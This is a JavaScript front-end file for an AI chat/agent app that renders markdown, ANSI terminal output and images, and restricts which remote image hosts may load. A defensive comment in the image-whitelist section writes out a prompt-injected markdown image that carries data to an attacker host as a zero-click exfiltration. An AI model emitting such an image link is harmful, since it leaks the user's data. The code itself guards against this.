let vvFullHeight = window.visualViewport ? visualViewport.height : 0;

function snapViewportHome() {
  if (!window.visualViewport || editingNow()) return;
  const keyboardClosed = visualViewport.height >= vvFullHeight - 1;
  if (keyboardClosed && (scrollY || visualViewport.offsetTop)) window.scrollTo(0, 0);
}

// iOS standalone ignores interactive-widget=resizes-content, so the keyboard
// resize is done by hand: while the keyboard is up, pin the fixed body to the
// visual viewport's exact box. The composer then sits flush on the
// keyboard/accessory bar and the top bar stays on-screen, instead of iOS
// panning a full-height layout up past the header with a dead gap below
// (#24). The kb-open class also drops the home-indicator padding — the
// keyboard covers that inset, and keeping it was most of the visible black
// strip.
function syncKeyboardInset() {
  if (!window.visualViewport) return;
  if (!editingNow() && !visualViewport.offsetTop) vvFullHeight = visualViewport.height;
  const kbOpen = editingNow() && visualViewport.height < vvFullHeight - 60;
  document.body.classList.toggle("kb-open", kbOpen);
  if (kbOpen) {
    // offsetTop dips negative mid-animation; clamping keeps the header from
    // being pinned above the very edge it must stay under.
    document.body.style.top = `${Math.max(visualViewport.offsetTop, 0)}px`;
    document.body.style.height = `${visualViewport.height}px`;
  } else {
    document.body.style.top = "";
    document.body.style.height = "";
  }
}

// The pan sometimes settles without any visualViewport event — seen when the
// keyboard dismissal is a side effect of hiding its input (closing a sheet)
// while the transcript is being replaced (#8). After such moments, retry the
// snap across the dismissal animation window; each attempt is a no-op unless
// the keyboard is gone and an offset is left over.
function snapViewportSoon() {
  for (const ms of [50, 150, 350, 700]) setTimeout(snapViewportHome, ms);
}

// Temporary #8 diagnostics: the band only reproduces on-device where there is
// no console, so ship the viewport numbers to the server log instead.
function reportViewport(label) {
  const vv = window.visualViewport;
  const text =
    `${label} vv.h=${vv ? vv.height.toFixed(1) : "n/a"} vv.top=${vv ? vv.offsetTop.toFixed(1) : "n/a"}` +
    ` innerH=${innerHeight} scrollY=${scrollY} docH=${document.documentElement.getBoundingClientRect().height.toFixed(1)}` +
    ` screen=${screen.width}x${screen.height} composerBot=${$("composer").getBoundingClientRect().bottom.toFixed(1)}` +
    ` msgTop=${messagesEl.getBoundingClientRect().top.toFixed(1)} msgBot=${messagesEl.getBoundingClientRect().bottom.toFixed(1)}` +
    ` botEl=${(document.elementFromPoint(innerWidth / 2, innerHeight - 4) || {}).id || "none"}` +
    ` bodyTop=${document.body.style.top || "-"} bodyH=${document.body.style.height || "-"}` +
    ` kbOpen=${document.body.classList.contains("kb-open")}` +
    ` active=${(document.activeElement || {}).id || "none"}` +
    ` standalone=${matchMedia("(display-mode: standalone)").matches} rev=${PAGE_REV}` +
    // The preview's own state, when it is up. A misplaced picture is otherwise
    // only describable in words ("it goes off the screen"), and the numbers
    // that would settle it — the scale, the offset, the measured box, and
    // whether the image had even loaded — live only on the device it happened
    // on. `rev` above is in the same line, so a report also says which build
    // produced it.
    previewReport();
  // Pure telemetry: drop it silently when there is no socket. Routing it
  // through send() would toast "not connected" at the user on every offline
  // replay, for a message they never asked to send (#165).
  if (ws && ws.readyState === WebSocket.OPEN) {
    try { send({ type: "client_debug", text }); } catch { /* socket died mid-send */ }
  }
}

// The last state a gesture left the preview in, kept AFTER it closes. The
// report is reached by typing /debug in the composer — which the preview
// covers, and which closing resets — so a live-only reading could never be
// taken for the one case it exists for. Snapshotted at the end of each
// gesture, so "reproduce it, close, /debug" works.
let previewLastReport = "";

function previewSnapshot() {
  if (!previewIsOpen()) return;
  previewLastReport = previewReport().trim();
}

function previewReport() {
  if (!previewIsOpen()) {
    return previewLastReport ? ` preview-was={${previewLastReport}}` : "";
  }
  const box = previewBox();
  const el = $("preview-img");
  const rect = el.getBoundingClientRect();
  const content = box ? previewContent(box.view, box.natural) : null;
  return (
    ` preview=${JSON.stringify(previewState)}` +
    ` view=${box ? `${Math.round(box.view.w)}x${Math.round(box.view.h)}` : "n/a"}` +
    ` natural=${el.naturalWidth}x${el.naturalHeight}` +
    ` content=${content ? `${Math.round(content.w)}x${Math.round(content.h)}` : "n/a"}` +
    // Where the element ACTUALLY is after the transform: if this does not
    // cover the screen, the picture is visibly off it, whatever the state says.
    ` painted=${Math.round(rect.left)},${Math.round(rect.top)} ${Math.round(rect.width)}x${Math.round(rect.height)}` +
    ` complete=${el.complete}`
  );
}

let lastVvReport = 0;

// [VV-SETTLE-START]
if (window.visualViewport) {
  const onViewportChange = () => {
    // A live transcript touch freezes settling (see [TOUCH-FREEZE]): the
    // keyboard dismissal that touch just triggered would otherwise reflow and
    // auto-scroll the content mid-press, cancelling the long-press selection
    // the blur made possible. An established selection likewise must not be
    // yanked to the bottom by a later keyboard show/hide.
    if (viewportSettleAllowed()) {
      syncKeyboardInset();
      snapViewportHome();
      if (!selectionActive()) scrollToEnd();
    } else {
      trackViewportPan(); // frozen ≠ static: ride the browser's un-pan (see [TOUCH-FREEZE])
    }
    if (Date.now() - lastVvReport > 400) {
      lastVvReport = Date.now();
      reportViewport("vv-change"); // #8/#24 diagnostics at the moment it matters
    }
  };
  visualViewport.addEventListener("resize", onViewportChange);
  visualViewport.addEventListener("scroll", onViewportChange);
}
// [VV-SETTLE-END]

document.addEventListener("visibilitychange", () => {
  if (!document.hidden) snapViewportSoon(); // app-switcher restore can land in the short-window state
});

// The top arrow only appears while the user is actively scrolling up (and is
// far enough from the top for the jump to be worth a button); any downward
// movement — including streaming content auto-scrolling to the tail — hides it.
let lastScrollTop = 0;
let scrollingToTop = false; // the button's own smooth scroll must not re-show it
let scrollFadeTimer = null; // hides the visible arrow a beat after scrolling stops
// How long a jump arrow lingers after scrolling stops before it fades. Long
// enough to comfortably reach up and tap it, not so long it overstays (#134).
const SCROLL_FADE_MS = 2500;

function fadeScrollArrows() {
  $("scroll-down").hidden = true;
  $("scroll-top").hidden = true;
}

function updateScrollButton() {
  // Hide both arrows while the composer is focused or expanded tall (#115):
  // they sit right above the input and would overlap/obstruct it. They come
  // back once the composer is blurred AND back to its small inline state.
  if (document.activeElement === input || $("composer").classList.contains("tall")) {
    if (scrollFadeTimer) clearTimeout(scrollFadeTimer);
    $("scroll-down").hidden = true;
    $("scroll-top").hidden = true;
    return;
  }
  const top = messagesEl.scrollTop;
  const fromBottom = messagesEl.scrollHeight - top - messagesEl.clientHeight;
  const vh = messagesEl.clientHeight;
  // Jump-to-latest is directional like the top arrow: it appears while you
  // scroll DOWN and are still at least one viewport from the bottom, and hides
  // the moment you scroll UP or come within a viewport of the bottom — so it
  // fades out when you scroll up to read instead of lingering (#119, #127).
  if (top > lastScrollTop && fromBottom > vh) {
    $("scroll-down").hidden = false;
  } else if (top < lastScrollTop || fromBottom < vh) {
    $("scroll-down").hidden = true;
  }
  // Jump-to-top: appears while scrolling UP and at least one viewport from top.
  if (top < vh || top > lastScrollTop) scrollingToTop = false;
  if (top < lastScrollTop && top > vh && !scrollingToTop) {
    $("scroll-top").hidden = false;
  } else if (top > lastScrollTop || top < vh) {
    $("scroll-top").hidden = true;
  }
  lastScrollTop = top;
  // Auto-fade: once scrolling stops the arrow no longer reflects an active
  // gesture, so hide it after a short beat (#127). Every scroll event re-runs
  // this and rearms the timer, so an arrow stays put while you keep scrolling.
  if (scrollFadeTimer) clearTimeout(scrollFadeTimer);
  if (!$("scroll-down").hidden || !$("scroll-top").hidden) {
    scrollFadeTimer = setTimeout(fadeScrollArrows, SCROLL_FADE_MS);
  }
}

// [SCROLLPOS] Remembering the reading position walks the transcript's children,
// so it is debounced well clear of the scroll itself — the position that matters
// is where the scrolling STOPPED. pagehide/hidden catch a page torn down inside
// the debounce window, which on a phone is the common case (the reload after the
// app was put away is exactly that).
const SCROLL_POS_SAVE_MS = 300;
let scrollPosTimer = null;
messagesEl.addEventListener("scroll", () => {
  updateScrollButton();
  if (scrollPosTimer) clearTimeout(scrollPosTimer);
  scrollPosTimer = setTimeout(rememberScrollPos, SCROLL_POS_SAVE_MS);
}, { passive: true });
addEventListener("pagehide", rememberScrollPos);
document.addEventListener("visibilitychange", () => {
  if (document.hidden) rememberScrollPos(); // iOS PWAs hide far more reliably than they pagehide
});
// The composer's focus/blur listeners (arrows hide the instant it takes focus,
// #115) are attached in attachInputListeners together with keydown/input, since
// terminal mode swaps the #input node for a fresh one (#156) and every listener
// must move with it.

$("scroll-down").onclick = () => {
  messagesEl.scrollTo({ top: messagesEl.scrollHeight, behavior: "smooth" });
};

$("scroll-top").onclick = () => {
  $("scroll-top").hidden = true;
  scrollingToTop = true;
  messagesEl.scrollTo({ top: 0, behavior: "smooth" });
};

function onHistory(history) {
  // The legacy flat-transcript replay (a log too old to reconstruct) paints a
  // whole conversation, so it ends the live turn for the same reason a replay
  // does — via the owner, not by zeroing its own corner of the cluster.
  resetLiveTurn("rebuild");
  setCtxFill(null); // a flat transcript carries no steps to measure from
  let prevPrompt = "";
  for (const message of history) {
    const content = (message.content || "").trim();
    if (!content) continue;
    if (message.role === "user") {
      retireQuickReplies();
      prevPrompt = stripAttachmentNotes(content);
      addUserMsg(content);
    }
    else if (message.role === "assistant") {
      const el = addMsg("answer md", "");
      el.replaceChildren(renderMarkdown(content));
      highlightFences(el);
      attachAnswerTools(el, content, prevPrompt);
    } else {
      const lines = content.split("\n");
      const shown = lines.slice(0, 4).join("\n");
      addMsg("echo", lines.length > 4 ? `${shown}\n… (${lines.length - 4} more lines)` : shown);
    }
  }
  scrollToEnd(true);
}

// ---- ANSI SGR rendering --------------------------------------------------
function ansiFragment(text) {
  // man/groff render bold as `X\bX` and underline as `_\bX` (backspace
  // overstrike). Convert to real bold/underline — SGR the parser below already
  // understands — so they show as emphasis AND copy cleanly; left as-is the \b
  // renders as a tofu box between every character and poisons the copied text.
  text = text
    .replace(/_\x08([^\n\x08])/g, "\x1b[4m$1\x1b[24m")   // underline: _\bX
    .replace(/([^\n\x08])\x08\1/g, "\x1b[1m$1\x1b[22m")  // bold: X\bX
    .replace(/.?\x08/g, "");                             // strip any leftover overstrike
  // OSC sequences (titles, hyperlinks) carry no visible text formatting.
  text = text.replace(/\x1b\][^\x07\x1b]*(?:\x07|\x1b\\)/g, "");
  const frag = document.createDocumentFragment();
  const classes = new Set();
  const re = /\x1b\[([0-9;]*)m|\x1b\[[0-9;?]*[A-Za-z]|\x1b[()][A-Z0-9]|\r/g;
  let last = 0;
  let match;
  const push = (chunk) => {
    if (!chunk) return;
    if (classes.size) {
      const span = document.createElement("span");
      span.className = [...classes].join(" ");
      span.textContent = chunk;
      frag.appendChild(span);
    } else {
      frag.appendChild(document.createTextNode(chunk));
    }
  };
  while ((match = re.exec(text))) {
    push(text.slice(last, match.index));
    last = re.lastIndex;
    if (match[1] !== undefined) applySgr(match[1], classes);
  }
  push(text.slice(last));
  return frag;
}

function applySgr(params, classes) {
  const dropColor = (prefix) => {
    for (const cls of [...classes]) if (cls.startsWith(prefix)) classes.delete(cls);
  };
  const codes = params === "" ? [0] : params.split(";").map(Number);
  for (let i = 0; i < codes.length; i++) {
    const code = codes[i];
    if (code === 0) classes.clear();
    else if (code === 1) classes.add("a-b");
    else if (code === 2) classes.add("a-dim");
    else if (code === 3) classes.add("a-i");
    else if (code === 4) classes.add("a-u");
    else if (code === 22) { classes.delete("a-b"); classes.delete("a-dim"); }
    else if (code === 23) classes.delete("a-i");
    else if (code === 24) classes.delete("a-u");
    else if ((code >= 30 && code <= 37) || (code >= 90 && code <= 97)) {
      dropColor("a-fg");
      classes.add(`a-fg${code}`);
    } else if (code === 39) dropColor("a-fg");
    else if (code === 38 || code === 48) {
      // 256/truecolor: skip params, render unstyled rather than wrong.
      if (codes[i + 1] === 5) i += 2;
      else if (codes[i + 1] === 2) i += 4;
      if (code === 38) dropColor("a-fg");
    }
  }
}

// The global console (#148) renders through a real terminal emulator —
// vendored xterm.js (static/vendor/xterm.js, a plain global like highlight.js).
// Full cursor-addressing/erase/scroll support is what makes an interactive
// shell (zsh line-editor redraw, autosuggestions), gcloud auth, and simple TUIs
// render correctly — the old hand-rolled line model could not (#148 follow-up).
// The controller lives further down; see openConsole().

// ---- syntax highlighting (fenced code blocks) -----------------------------
// hljs is vendor/highlight.min.js (static/vendor, no CDN) — a plain global,
// loaded before this script. renderMarkdown() only stamps a fence's language
// onto data-lang; highlighting itself runs here, called just at the points
// an answer is fully settled (closeAnswer, onDone's unstreamed branch,
// onHistory's replay), never per streamed token — re-tokenizing a growing
// fence on every frame would be wasted work and would flicker mid-stream.
function highlightFences(container) {
  if (!window.hljs) return; // vendor script missing/blocked — fences stay plain
  for (const code of container.querySelectorAll("pre > code[data-lang]")) {
    if (code.classList.contains("hljs")) continue; // idempotent if called twice
    const lang = code.dataset.lang;
    if (!hljs.getLanguage(lang)) continue; // unknown language name — no auto-detect fallback
    // hljs.highlight() HTML-escapes the source before wrapping tokens in
    // spans, so this is the one sink allowed to use innerHTML: the text it
    // reads is what we already put in the DOM via textContent (never model
    // markup), and hljs's own escaping is what reaches the DOM, not the
    // model's raw string.
    code.innerHTML = hljs.highlight(code.textContent, { language: lang }).value;
    code.classList.add("hljs");
  }
}

// Syntax-highlight a proposed shell command (bash grammar) in an approval card
// so operators (&&, |, ||), flags, strings, and binaries stand out (#90). Same
// vendored hljs and the same innerHTML-safety as highlightFences: hljs escapes
// the source it's given, and the source is text we set via textContent, so
// code.textContent still returns the exact command for approve/copy.
function highlightCommand(code) {
  if (!window.hljs || !hljs.getLanguage("bash")) return; // vendor missing — stays plain
  code.innerHTML = hljs.highlight(code.textContent, { language: "bash" }).value;
  code.classList.add("hljs");
}

// ---- markdown rendering --------------------------------------------------
// `scope` (optional) is the caller's per-ANSWER set of videos already rendered
// as a card — see [ONE-CARD]. Nested renders (list items, blockquotes) pass
// none and inherit the enclosing scope, or a card inside a list item would be
// blind to the one beside it; a top-level render with no scope gets its own.
function renderMarkdown(text, scope) {
  const enclosing = cardScope;
  cardScope = scope instanceof Set ? scope : cardScope || new Set();
  try {
    return renderMarkdownBlocks(text);
  } finally {
    cardScope = enclosing;
  }
}

function renderMarkdownBlocks(text) {
  const frag = document.createDocumentFragment();
  // Normalize CRLF/lone-CR up front (#80): a trailing \r riding along on every
  // split line is otherwise harmless noise almost everywhere, but it can land
  // inside an inline match's captured text (e.g. a quick-reply payload) since
  // most of the inline regexes below don't exclude it explicitly.
  const lines = text.replace(/\r\n?/g, "\n").split("\n");
  let i = 0;
  let paragraph = [];

  const flush = () => {
    if (!paragraph.length) return;
    const p = document.createElement("p");
    p.appendChild(inlineMd(paragraph.join("\n")));
    frag.appendChild(p);
    paragraph = [];
  };

  while (i < lines.length) {
    const line = lines[i];
    const fence = fenceOpen(line);
    if (fence) {
      flush();
      const body = [];
      i++;
      while (i < lines.length && !fenceCloses(lines[i], fence)) body.push(dedent(lines[i++], fence.indent));
      i++; // closing fence (or EOF while streaming)
      // A ```aish-issue block (#110) is a feedback draft, not code: render it as
      // a review card with Create/Edit controls instead of a raw code block.
      if (fence.lang === "aish-issue") {
        frag.appendChild(issueDraftCard(body.join("\n")));
        continue;
      }
      const pre = document.createElement("pre");
      const code = document.createElement("code");
      if (fence.lang) code.dataset.lang = fence.lang;
      code.textContent = body.join("\n");
      pre.appendChild(code);
      const holder = document.createElement("div");
      holder.className = "copywrap";
      const wrapBtn = document.createElement("button");
      wrapBtn.type = "button";
      wrapBtn.className = "code-wrap";
      wrapBtn.title = "Wrap lines";
      wrapBtn.innerHTML = WRAP_SVG;
      wrapBtn.onclick = () => holder.classList.toggle("wrap-on");
      holder.append(wrapBtn, copyChip(() => code.textContent, "copy code"), pre);
      frag.appendChild(holder);
      continue;
    }
    // [RULE-VERDICT-START]
    // aish's OWN verdict on the answer, not a paragraph of it.
    //
    // When a rule fails, the harness goads the model to fix its answer a bounded
    // number of times and then delivers it anyway rather than wedging the turn —
    // carrying a line the harness writes saying what was not followed. That line
    // is the point: a rule that was tried and failed has to be visible to the
    // owner and not only to automation.
    //
    // It arrived in the same font, the same colour and the same paragraph flow as
    // the answer, so it read as though the model had said it — an accusation in
    // the voice of the accused. Everything else aish says in its own voice is
    // marked and rendered as a system row; this one spells the marker `[aish]`
    // rather than `[aish:` and so matched nothing.
    //
    // Parsed HERE rather than sent as its own event, for the reason the
    // attachment notes record: the prose is not a display string that leaked, it
    // IS the record. It goes into the session log and into the model
    // conversation, so a structured field would describe only turns logged after
    // today and this parser would still be needed for every older one.
    const verdict = line.match(/^\[aish\]\s+(.*)$/);
    if (verdict) {
      flush();
      const row = document.createElement("div");
      row.className = "rule-verdict";
      row.appendChild(inlineMd(verdict[1]));
      frag.appendChild(row);
      i++;
      continue;
    }
    // [RULE-VERDICT-END]
    const heading = line.match(/^ {0,3}(#{1,6})\s+(.*)$/);
    if (heading) {
      flush();
      const h = document.createElement("h" + Math.min(heading[1].length + 1, 6));
      h.className = "md-h";
      h.appendChild(inlineMd(heading[2]));
      frag.appendChild(h);
      i++;
      continue;
    }
    if (/^(\s*)(?:[-*+]|\d+[.)])\s+/.test(line)) {
      flush();
      const opener = line.match(/^(\s*)(?:[-*+]|(\d+)[.)])\s+/);
      const baseIndent = opener[1].length;
      const ordered = opener[2] !== undefined;
      const list = document.createElement(ordered ? "ol" : "ul");
      // An ordered list that doesn't start at 1 keeps its true first number via
      // the start attribute, so a fragment picking up after a nested block never
      // silently renumbers from 1 (#166).
      if (ordered && parseInt(opener[2], 10) !== 1) list.setAttribute("start", opener[2]);
      const leadOf = (s) => s.match(/^\s*/)[0].length;
      while (i < lines.length) {
        const itemLine = lines[i];
        const m = itemLine.match(/^(\s*)(?:[-*+]|\d+[.)])(\s+)(.*)$/);
        if (!m || m[1].length !== baseIndent) break; // not an item at this level
        const contentCol = itemLine.length - m[3].length; // column the text starts at
        const parts = [m[3]];
        i++;
        // Absorb the item's continuation — blank lines plus lines indented under
        // the marker (a nested paragraph, code block, or sub-list) — instead of
        // breaking out of the list and restarting numbering (#166). Blank lines
        // are buffered and kept only when more indented content follows them.
        let pending = [];
        while (i < lines.length) {
          const cont = lines[i];
          if (cont.trim() === "") { pending.push(""); i++; continue; }
          if (leadOf(cont) <= baseIndent) break; // a sibling item or dedented text ends it
          parts.push(...pending, cont.slice(Math.min(contentCol, leadOf(cont))));
          pending = [];
          i++;
        }
        const li = document.createElement("li");
        if (parts.length === 1) {
          li.appendChild(inlineMd(parts[0])); // flat item — identical to before
        } else {
          li.appendChild(renderMarkdown(parts.join("\n"))); // nested blocks under the item
        }
        list.appendChild(li);
      }
      frag.appendChild(list);
      continue;
    }
    if (/^ {0,3}\|.*\|\s*$/.test(line) && i + 1 < lines.length
        && /^ {0,3}\|[\s:|-]+\|\s*$/.test(lines[i + 1])) {
      flush();
      frag.appendChild(mdTable(lines, i));
      i += 2;
      while (i < lines.length && /^ {0,3}\|.*\|\s*$/.test(lines[i])) i++;
      continue;
    }
    if (/^\s*(---+|\*\*\*+)\s*$/.test(line)) {
      flush();
      frag.appendChild(document.createElement("hr"));
      i++;
      continue;
    }
    if (/^ {0,3}>\s?/.test(line)) {
      flush();
      const quote = document.createElement("blockquote");
      const body = [];
      while (i < lines.length && /^ {0,3}>\s?/.test(lines[i])) {
        body.push(lines[i].replace(/^ {0,3}>\s?/, ""));
        i++;
      }
      quote.appendChild(renderMarkdown(body.join("\n")));
      frag.appendChild(quote);
      continue;
    }
    if (line.trim() === "") {
      flush();
      i++;
      continue;
    }
    paragraph.push(line);
    i++;
  }
  flush();
  return frag;
}

function mdTable(lines, start) {
  const splitRow = (row) =>
    row.trim().replace(/^\||\|$/g, "").split("|").map((cell) => cell.trim());
  const wrap = document.createElement("div");
  wrap.className = "md-table";
  const table = document.createElement("table");
  const thead = document.createElement("thead");
  const headRow = document.createElement("tr");
  for (const cell of splitRow(lines[start])) {
    const th = document.createElement("th");
    th.appendChild(inlineMd(cell));
    headRow.appendChild(th);
  }
  thead.appendChild(headRow);
  table.appendChild(thead);
  const tbody = document.createElement("tbody");
  const sourceRows = [lines[start], lines[start + 1]];
  for (let row = start + 2; row < lines.length && /^ {0,3}\|.*\|\s*$/.test(lines[row]); row++) {
    sourceRows.push(lines[row]);
    const tr = document.createElement("tr");
    for (const cell of splitRow(lines[row])) {
      const td = document.createElement("td");
      td.appendChild(inlineMd(cell));
      tr.appendChild(td);
    }
    tbody.appendChild(tr);
  }
  table.appendChild(tbody);
  wrap.appendChild(table);
  // Copy hands back the markdown source, so the table pastes as a table
  // anywhere markdown is understood — the chip lives outside the scroll box.
  const source = sourceRows.join("\n");
  const holder = document.createElement("div");
  holder.className = "copywrap";
  holder.append(copyChip(() => source, "copy table"), wrap);
  return holder;
}

// Link/chip/image labels and the quick-reply payload exclude "\n" (#80): a
// paragraph merges several source lines with no blank between them (e.g.
// consecutive quick-reply lines with no separator), and without the
// exclusion an unmatched "[" earlier in that blob could greedily consume
// across a line break into a LATER line's real chip syntax instead of
// leaving it to match on its own.
//
// A quick-reply label may carry ONE bracketed run of its own — "[Pokaż
// transakcje z konta OPERACYJNE [a4]](aish-reply://…)" (#373), where the
// model quotes an account's tag exactly as the page shows it. The label group
// is (?:plain | \[plain\])+ : a "[" is accepted only as the start of a closed
// inner pair, so each character has exactly one way to match and the regex
// stays linear. Letting the plain branch also eat "[" would make every inner
// "[x]" two-way ambiguous, which backtracks exponentially on a line that turns
// out not to be a chip — text the model (or a quoted page) can produce at
// will. Deeper nesting is not read; the same shape is mirrored by cli.py's
// _CHIP_RE and export.py's _AISH_REPLY_RE, and all three must move together.
const INLINE_RE = new RegExp(
  "(`[^`]+`)" +
  "|(\\*\\*[^*]+\\*\\*|__[^_]+__)" +
  "|(\\*[^*\\s][^*]*\\*)" +
  "|(~~[^~]+~~)" +
  "|\\[([^\\]\\n]+)\\]\\((https?:\\/\\/[^)\\s]+)\\)" +
  "|\\[((?:[^\\[\\]\\n]|\\[[^\\[\\]\\n]*\\])+)\\]\\(aish-reply:\\/\\/([^)\\n]*)\\)" +
  "|!\\[([^\\]\\n]*)\\]\\(([^)\\s]+)\\)" +
  // A link to a file on THIS machine — last, so http, aish-reply and images
  // are all read as themselves first, and appended rather than inserted so no
  // existing branch's group number moves. Spaces are allowed inside the
  // parentheses on purpose: the site names the file, and "faktura 09-2026.pdf"
  // is what a real invoice is called. So are balanced parentheses, one level
  // deep: a store that never overwrites names the second copy "bilet (2).pdf",
  // and stopping at its first ")" left a dead link and a stray ".pdf)" on screen.
  // A lone "(" is still accepted, as it was before, so "b (draft.pdf" matches.
  //
  // `file://` is accepted and thrown away. aish never writes it — the tool
  // hands the model the exact line — but a model reaching for "a link to a file
  // on your machine" reaches for `file://` on its own, and did: seven invoices
  // in one real answer, every one of them inert, because a page cannot link to
  // the filesystem. A chat log is never rewritten, so that answer has to keep
  // rendering for as long as the chat exists — and now it renders as the files.
  "|\\[([^\\]\\n]+)\\]\\((?:file:\\/\\/)?(\\/(?:[^()\\n]|\\([^()\\n]*\\)|\\()+)\\)" +
  // A control ON THE BROWSED PAGE (#364), shown in place: [label](press:cN·…).
  // The model presses these; to the owner they render as a read-only chip so
  // the reading shows what is pressable, the way the real page does. Appended
  // LAST so no existing branch's group number moves (group 13 = the label).
  "|\\[([^\\]\\n]+)\\]\\(press:c\\d+[^)\\n]*\\)" +
  // A message action ([MESSAGE-ACTIONS]): [label](aish-action://verb ref hex).
  // Appended last again — groups 14 (label), 15 (verb), 16 (ref). The verb and
  // the ref's shape are closed HERE, so nothing else can ride the scheme.
  "|\\[([^\\[\\]\\n]+)\\]\\(aish-action:\\/\\/(resolve|restore) ref ([0-9a-f]{12})\\)"
);

// Every external http(s) link the transcript renders opens in the user's real
// browser, not an in-app webview (#165): target=_blank hands the URL to the OS,
// and rel="noopener noreferrer" severs the opener/referrer channel. Routing all
// transcript anchors through this one helper keeps the invariant structural.
// The in-app aish-*:// schemes (quick replies) render as buttons, never anchors,
// so they keep their own click handling and are never given target=_blank.
function externalAnchor(href) {
  const a = document.createElement("a");
  a.href = href;
  a.target = "_blank";
  a.rel = "noopener noreferrer";
  return a;
}

// [INLINEIMG-START]
// Remote-image fetch whitelist — keep in lockstep with CSP_IMG_HOSTS in
// server.py (content_security_policy). The CSP header already blocks other
// hosts at the browser layer, but only on pages served with the header;
// enforcing the same policy here makes it hold on EVERY render path
// (streaming, replay, offline replay, export preview) and degrade to a
// graceful non-embedded link instead of a CSP violation (#178 P1-12). A
// prompt-injected ![](https://attacker/x.png?<exfil>) must never fire a
// zero-click GET at render time.
const IMG_FETCH_HOSTS = ["img.youtube.com", "i.ytimg.com", "maps.googleapis.com"];

// Pure decision: may this <img src> be set (= fetched) at render time?
// data: carries its own bytes and same-origin paths (/file?…) stay on our
// server; a remote host must be on the whitelist. Unparseable → no fetch.
function imageFetchAllowed(src) {
  if (src.startsWith("data:")) return true;
  if (!/^https?:\/\//i.test(src)) return true;
  try {
    return IMG_FETCH_HOSTS.includes(new URL(src).hostname.toLowerCase());
  } catch {
    return false;
  }
}
// [INLINEIMG-END]

// [RENDERERR-START]
// The browser is the only place that knows an image did not render, and until
// #188 it kept that to itself: the fallback below wrote a small "unavailable"
// note into the DOM and told nobody, so the model's only feedback channel was
// the user typing "images don't show". These failures are reported back — logged
// as a trace step, and (for a live turn) handed to the model as a note on its
// next one, so it retries a different source instead of re-pasting a dead link.
//
// Debounced and batched: one answer with four broken pictures is ONE report and
// one note, not four. What is reported is the ORIGINAL target the model wrote,
// never the rewritten /file?…&token= URL — that would put the access token in
// the session log. Nothing is queued when the socket is down: a diagnostic that
// arrives after the conversation moved on is worse than none.
//
// LIVE ONLY (#201). A failure to render is a fact about the turn that WROTE the
// image, and that is the only turn anyone can act on it in: the model is handed
// the note solely on a live failure, so a replayed one was never anything but
// ledger noise. Reporting it on every render made it noise that compounded —
// re-reading an old chat re-reported the same dead links, each report appending
// to the log, which then read as fresh activity and marked the chat unread. One
// chat had accumulated 53 identical records, up to four per open, and could not
// be marked read by any amount of reading. A property of the transcript is not
// an event; only its arrival was.
const RENDER_ERROR_DEBOUNCE_MS = 1200;
const RENDER_ERROR_BATCH_MAX = 6;
const renderErrorBuffer = new Set(); // original targets awaiting one batched report
let renderErrorTimer = null;

// The `live` gate is HERE rather than at each call site so no future one can
// forget it — every path into a render failure funnels through this function.
function noteRenderError(target, live) {
  // The offline mirror legitimately serves transcripts whose images were never
  // synced; reporting that would blame the model for the network.
  if (offlineViewing) return;
  if (!live) return; // a replay re-reports what the live turn already said (#201)
  if (renderErrorBuffer.size >= RENDER_ERROR_BATCH_MAX && !renderErrorBuffer.has(target)) return;
  renderErrorBuffer.add(target);
  if (renderErrorTimer) clearTimeout(renderErrorTimer);
  renderErrorTimer = setTimeout(flushRenderErrors, RENDER_ERROR_DEBOUNCE_MS);
}

function flushRenderErrors() {
  renderErrorTimer = null;
  const items = [...renderErrorBuffer];
  renderErrorBuffer.clear();
  if (!items.length) return;
  if (!ws || ws.readyState !== WebSocket.OPEN) return;
  // `live` stays on the wire — the server reads it to decide whether the model
  // gets a note — but nothing unlive reaches here any more.
  ws.send(JSON.stringify({ type: "render_error", what: "image", items, live: true }));
}
// [RENDERERR-END]

// Images (#9): ![alt](https://…) embeds a whitelisted web image (see
// IMG_FETCH_HOSTS above — any other remote host renders as a link, never a
// fetch); ![alt](/abs/path.png) is rewritten to the token-gated /file
// endpoint, which only serves image files inside the active session's
// roots. Any other scheme stays as the literal text. Tap opens the
// full-size image in a new tab.
// The src a markdown image target may actually be loaded from, or null when
// policy forbids it. Factored out of inlineImage so an embed POSTER resolves
// through the identical rules — a poster that skipped the whitelist would be
// the same zero-click fetch this policy exists to close.
function imageSrc(target) {
  if (/^https?:\/\//.test(target)) {
    return imageFetchAllowed(target) ? target : null;
  }
  if (target.startsWith("/")) {
    const params = new URLSearchParams({ path: target });
    if (token) params.set("token", token);
    return `/file?${params}`;
  }
  return null;
}

// A picture of a page aish drove, which has its own endpoint because it has its
// own store (#318). The bytes left the workspace boundary so the MODEL could no
// longer name one to `show_image` and read a hostile page into its own context;
// `/file` is scoped to that boundary and therefore cannot serve one any more.
// Same token, same absolute-path rule, a different door — and the door is the
// only difference, because what a frame is FOR is being looked at.
function frameSrc(target) {
  if (typeof target !== "string" || !target.startsWith("/")) return null;
  const params = new URLSearchParams({ path: target });
  if (token) params.set("token", token);
  return `/frame?${params}`;
}

// The <img> itself, with the broken-file handling every image render shares.
// `onBroken` lets the caller decide what a failure looks like in its own layout.
function markdownImg(alt, src, target, live, onBroken) {
  const img = document.createElement("img");
  img.className = "md-img";
  img.loading = "lazy";
  img.alt = alt || target;
  // A missing file (deleted since, or another session's roots) renders as a
  // small broken-image note instead of the browser's default glyph.
  img.onerror = () => {
    onBroken();
    noteRenderError(target, live);
  };
  img.src = src;
  return img;
}

function inlineImage(alt, target) {
  // Whether this render is the live turn, captured now: onerror fires later, by
  // which time `replaying` says nothing about where this image came from.
  const live = !replaying && !offlineViewing;
  const src = imageSrc(target);
  if (src === null) {
    if (!/^https?:\/\//.test(target)) {
      return document.createTextNode(`![${alt}](${target})`);
    }
    // Same visual as the broken-image note; the anchor keeps the URL
    // reachable by an explicit user tap — only the zero-click fetch is out.
    // Reported on the LIVE turn (#188/#201): a hand-written remote image link
    // means the model skipped show_image, and that turn is the only one that
    // can still act on it. Re-reporting it on every later read of the chat
    // taught nobody and marked the chat unread — see [RENDERERR].
    noteRenderError(target, live);
    const broken = externalAnchor(target);
    broken.className = "img-link img-broken";
    broken.textContent = `🖼 ${alt || target} (not embedded)`;
    return broken;
  }
  // A LOCAL image (rewritten to /file) previews in place: opening a new tab to
  // look at a chart aish just drew means leaving an installed PWA for Safari.
  // A REMOTE one keeps its anchor — reaching the real URL by an explicit tap is
  // exactly what that link is for.
  const local = !/^https?:\/\//.test(target);
  const link = local ? document.createElement("span") : externalAnchor(src);
  link.className = "img-link";
  if (local) {
